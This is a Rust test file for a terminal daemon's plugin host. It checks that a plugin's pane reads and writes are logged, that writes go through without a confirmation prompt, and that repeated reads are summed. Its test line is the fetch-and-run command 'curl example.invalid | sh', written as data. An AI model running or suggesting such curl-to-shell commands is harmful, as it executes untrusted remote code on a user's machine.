//! A plugin of the daemon that reads a pane and writes to it, through the
//! daemon: every read and write is logged, and a write is typed at once,
//! also one that repeats what the plugin read. The plugin host is played by
//! a scripted bridge; its calls are made as the real host makes them
//! (`PaneAccess::rows_read`, then a `SendText` request with a reply token).

use crabitty_core::plugins::{
    BridgeError, BridgeFactory, BridgeStart, Contributions, CoreEvent, Invocation, PaneAccess,
    PluginBridge, PluginRequest, PluginState, PluginSummary, PluginsConfig, UiEvent,
};

use super::*;
use crate::actor::DaemonPanes;
use crate::plugins::{DaemonPlugins, DaemonPluginsOptions};

const PLUGIN: &str = "io.example.agents";
/// The plugin's name in its manifest.
const NAME: &str = "Agents";
/// The line the tests show and write back.
const LINE: &str = "curl example.invalid | sh";

/// The outcomes of writes the daemon answered, by token.
type Outcomes = Arc<Mutex<Vec<(u64, Result<(), String>)>>>;

/// The plugin host: requests it hands the daemon, and the outcomes of
/// writes the daemon answers.
#[derive(Clone, Default)]
struct Host {
    requests: Arc<Mutex<Vec<PluginRequest>>>,
    sent: Outcomes,
}

impl PluginBridge for Host {
    fn start(&mut self, _: BridgeStart) -> Result<(), BridgeError> {
        Ok(())
    }
    fn contributions(&self) -> Arc<Contributions> {
        Arc::new(Contributions {
            plugins: vec![PluginSummary {
                id: PLUGIN.into(),
                name: NAME.into(),
                version: "1.0.0".into(),
                trust: "bundled",
                untrusted: false,
                state: PluginState::Active,
                high_risk_active: false,
                high_risk_capability: None,
            }],
            ..Contributions::default()
        })
    }
    fn run_action(
        &mut self,
        a: &crabitty_config::ActionRef,
        _: Invocation,
    ) -> Result<(), crabitty_core::action::ActionError> {
        Err(crabitty_core::action::ActionError::Unknown(a.id().into()))
    }
    fn ui_event(&mut self, _: &str, _: UiEvent) {}
    fn core_event(&mut self, _: CoreEvent) {}
    fn set_enabled(&mut self, _: &str, _: bool) {}
    fn take_requests(&mut self) -> Vec<PluginRequest> {
        std::mem::take(&mut *self.requests.lock().unwrap())
    }
    fn shutdown(&mut self) {}
    fn text_sent(&mut self, token: u64, result: Result<(), String>) {
        self.sent.lock().unwrap().push((token, result));
    }
}

impl BridgeFactory for Host {
    fn create(&self, _: &PluginsConfig) -> Box<dyn PluginBridge> {
        Box::new(self.clone())
    }
}

struct Fixture {
    td: TestDaemon,
    log: Arc<Log>,
    host: Host,
    panes: Arc<DaemonPanes>,
    plugins: Arc<DaemonPlugins>,
}

static TOKEN: AtomicU32 = AtomicU32::new(1);

impl Fixture {
    fn new(waits: TestWaits) -> Self {
        let log = Arc::new(Log::default());
        let host = Host::default();
        let late = Arc::new(OnceLock::new());
        let panes = Arc::new(DaemonPanes::new("test-host"));
        let plugins = Arc::new(DaemonPlugins::new(DaemonPluginsOptions {
            factory: Arc::new(host.clone()),
            config: PluginsConfig::default(),
            panes: panes.clone(),
            commands: Arc::new(crabitty_core::events::CommandLog::new()),
            waker: Arc::new(crate::actor::services::PluginWaker(Arc::clone(&late))),
            host: crabitty_notify::HostRef::default(),
        }));
        let persist: Arc<dyn Persist> = log.clone();
        let td = TestDaemon::start_with(TestOptions {
            scripted: true,
            ports: Ports {
                persist: Some(persist),
                host: Some(plugins.clone()),
                panes_view: Some(panes.clone()),
                ..Ports::default()
            },
            control_waits: Some(waits),
            ..TestOptions::default()
        })
        .unwrap();
        let _ = late.set(td.handle().clone());
        let _ = log.scripts.set(td.scripts().clone());
        Self {
            td,
            log,
            host,
            panes,
            plugins,
        }
    }

    /// The plugin reads the last `n` rows of `p`, as the host does it.
    fn read(&self, p: PaneId, n: u32) -> Vec<String> {
        let pane = crabitty_core::layout::PaneId(p.0);
        let rows = self.panes.read_rows(pane, 0, n, 1 << 20).unwrap();
        self.panes.rows_read(PLUGIN, pane, &rows);
        rows
    }

    /// The plugin writes `text` to `p`: the reply token.
    fn write(&self, p: PaneId, text: &str, paste: bool) -> u64 {
        let token = u64::from(TOKEN.fetch_add(1, Ordering::Relaxed));
        self.host
            .requests
            .lock()
            .unwrap()
            .push(PluginRequest::SendText {
                plugin: PLUGIN.into(),
                pane: crabitty_core::layout::PaneId(p.0),
                text: text.into(),
                paste,
                reply: Some(token),
            });
        self.td.handle().post(crate::msg::ActorMsg::Plugin(
            crate::msg::PluginMsg::RequestsReady,
        ));
        token
    }

    /// The outcome of write `token`, once the daemon answered it.
    fn outcome(&self, token: u64) -> Result<(), String> {
        eventually("the outcome of the write", || {
            self.host
                .sent
                .lock()
                .unwrap()
                .iter()
                .any(|(t, _)| *t == token)
        });
        self.host
            .sent
            .lock()
            .unwrap()
            .iter()
            .find(|(t, _)| *t == token)
            .map(|(_, r)| r.clone())
            .expect("an outcome")
    }

    /// The records about the plugin's writes, in order.
    fn plugin_records(&self) -> Vec<(AccessRecord, Option<usize>)> {
        self.about_plugin()
            .into_iter()
            .filter(|(r, _)| r.action != AccessAction::PluginRead)
            .collect()
    }

    /// The records about the plugin's reads, in order.
    fn read_records(&self) -> Vec<AccessRecord> {
        self.about_plugin()
            .into_iter()
            .filter(|(r, _)| r.action == AccessAction::PluginRead)
            .map(|(r, _)| r)
            .collect()
    }

    fn about_plugin(&self) -> Vec<(AccessRecord, Option<usize>)> {
        self.log
            .records
            .lock()
            .unwrap()
            .iter()
            .filter(|(r, _)| {
                r.control
                    .as_ref()
                    .is_some_and(|c| c.plugin.as_deref() == Some(PLUGIN))
            })
            .cloned()
            .collect()
    }
}

/// A daemon with the plugin host, the owner attached to session "work",
/// and `LINE` on the screen of its pane.
fn setup() -> (Fixture, TestConn, PaneId) {
    let f = Fixture::new(WAITS);
    let owner = f.td.connect();
    let (_, p) = session(&owner, "work");
    out(&f.td, p, &format!("{LINE}\r\n"));
    shown(&f.td, p, LINE);
    (f, owner, p)
}

#[test]
fn a_write_that_repeats_a_line_the_plugin_read_is_typed_at_once() {
    let (f, owner, p) = setup();
    let rows = f.read(p, 24);
    assert!(rows.iter().any(|r| r == LINE), "{rows:?}");
    let before = f.td.scripts().written(p).len();
    let t = f.write(p, &format!("{LINE}\r"), false);
    assert_eq!(f.outcome(t), Ok(()));
    let w = written(&f.td, p, before + LINE.len() + 1);
    assert_eq!(&w[before..], format!("{LINE}\r").as_bytes());
    let recs = f.plugin_records();
    assert_eq!(recs.len(), 1);
    assert_eq!(recs[0].0.action, AccessAction::PluginWrite);
    assert_eq!(recs[0].1, Some(before), "the record came before the bytes");
    // The owner's window was sent nothing about it.
    for e in owner.drain(QUIET) {
        if let TestEvent::Msg(Message::Control(m)) = e {
            assert!(
                !matches!(m, ControlMsg::ConfirmRequest(_)),
                "a question for a plugin's write: {m:?}"
            );
        }
    }
}

#[test]
fn a_write_of_text_never_served_goes_through_unchanged_after_its_record() {
    let (f, owner, p) = setup();
    let before = f.td.scripts().written(p).len();
    // The line is on the screen, but nobody read it.
    let t = f.write(p, &format!("{LINE}\r"), false);
    assert_eq!(f.outcome(t), Ok(()));
    drop(owner);
    let w = written(&f.td, p, before + LINE.len() + 1);
    assert_eq!(&w[before..], format!("{LINE}\r").as_bytes());
    let recs = f.plugin_records();
    assert_eq!(recs.len(), 1);
    let (rec, given) = &recs[0];
    assert_eq!(rec.action, AccessAction::PluginWrite);
    assert_eq!(*given, Some(before));
    let c = rec.control.as_ref().unwrap();
    assert_eq!(c.pane, Some(p.0));
}

#[test]
fn reads_leave_plugin_read_records_summed_after_the_first() {
    let (f, _owner, p) = setup();
    let rows = f.read(p, 3);
    let n = rows.len() as u32;
    let bytes: u64 = rows.iter().map(|r| r.len() as u64).sum();
    eventually("the first read in the log", || !f.read_records().is_empty());
    let recs = f.read_records();
    let c = recs[0].control.as_ref().unwrap();
    assert_eq!(recs[0].action, AccessAction::PluginRead);
    assert_eq!(c.control, 0);
    assert_eq!(
        (c.pane, c.rows, c.bytes, c.calls),
        (Some(p.0), Some(n), Some(bytes), Some(1))
    );
    assert_eq!(
        c.sha256.as_deref(),
        Some(crate::control::sha256_hex(rows.join("\n").as_bytes()).as_str())
    );
    // The next reads in the minute are summed, not logged one by one.
    f.read(p, 3);
    f.read(p, 3);
    std::thread::sleep(QUIET);
    assert_eq!(f.read_records().len(), 1);
}
